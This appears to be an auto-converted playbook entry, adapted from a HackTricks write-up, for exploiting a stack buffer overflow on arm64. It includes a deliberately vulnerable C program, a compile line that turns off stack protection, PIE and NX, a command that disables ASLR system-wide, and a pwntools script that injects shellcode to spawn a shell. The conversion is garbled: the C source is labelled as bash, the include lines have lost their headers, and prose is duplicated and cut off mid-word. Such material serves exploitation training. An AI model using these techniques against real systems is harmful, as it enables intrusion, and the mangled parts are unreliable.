---
id: challenge-stack-shellcode-arm64-59a6ae
name: Stack Shellcode - arm64
description: Compile without pie, canary and nx: {% code overflow="wrap" %}
category: pwn
triggers: [stack shellcode - arm64, buffer_overflow, unknown, stack, shellcode, arm64]
tools: [python, pwntools, gdb, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-d148812345c0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Stack Shellcode - arm64

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-d148812345c0.json` (`TECH-6FFAB929E9980250`)
**Source validation:** `imported`

## When to use

- Stack Shellcode - arm64
- buffer_overflow
- Unknown

## Steps

### 1. Code&#x20;

Compile without pie, canary and nx: {% code overflow="wrap" %}

```bash
#include 
#include 

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### 2. Code&#x20; (command 2)

Compile without pie, canary and nx: {% code overflow="wrap" %}

```bash
clang -o bof bof.c -fno-stack-protector -Wno-format-security -no-pie -z execstack
```

### 3. No ASLR & No canary - Stack Overflow&#x20;

To stop ASLR execute: To get the offset of the bof check this link. Exploit: The only "complicated" thing to find here would be the address in the stack to call. In my case I generated the exploit with the address found using gdb, but then when exploiting it it didn't work (because the stack address changed a bit). I opened the generated core file (gdb ./bog ./core) and checked the real address of the start of the shellcode. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Tea

```bash
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

### 4. No ASLR & No canary - Stack Overflow&#x20; (command 2)

To stop ASLR execute: To get the offset of the bof check this link. Exploit: The only "complicated" thing to find here would be the address in the stack to call. In my case I generated the exploit with the address found using gdb, but then when exploiting it it didn't work (because the stack address changed a bit). I opened the generated core file (gdb ./bog ./core) and checked the real address of the start of the shellcode. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Tea

```python
from pwn import *

# Load the binary
binary_name = './bof'
elf = context.binary = ELF(binary_name)

# Generate shellcode
shellcode = asm(shellcraft.sh())

# Start the process
p = process(binary_name)

# Offset to return address
offset = 72

# Address in the stack after the return address
ret_address = p64(0xfffffffff1a0)

# Craft the payload
payload = b'A' * offset + ret_address + shellcode

print("Payload length: "+ str(len(payload)))

# Send the payload
p.send(payload)

# Drop to an interactive session
p.interactive()
```

## Placeholders to review

`STDIN_FILENO`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
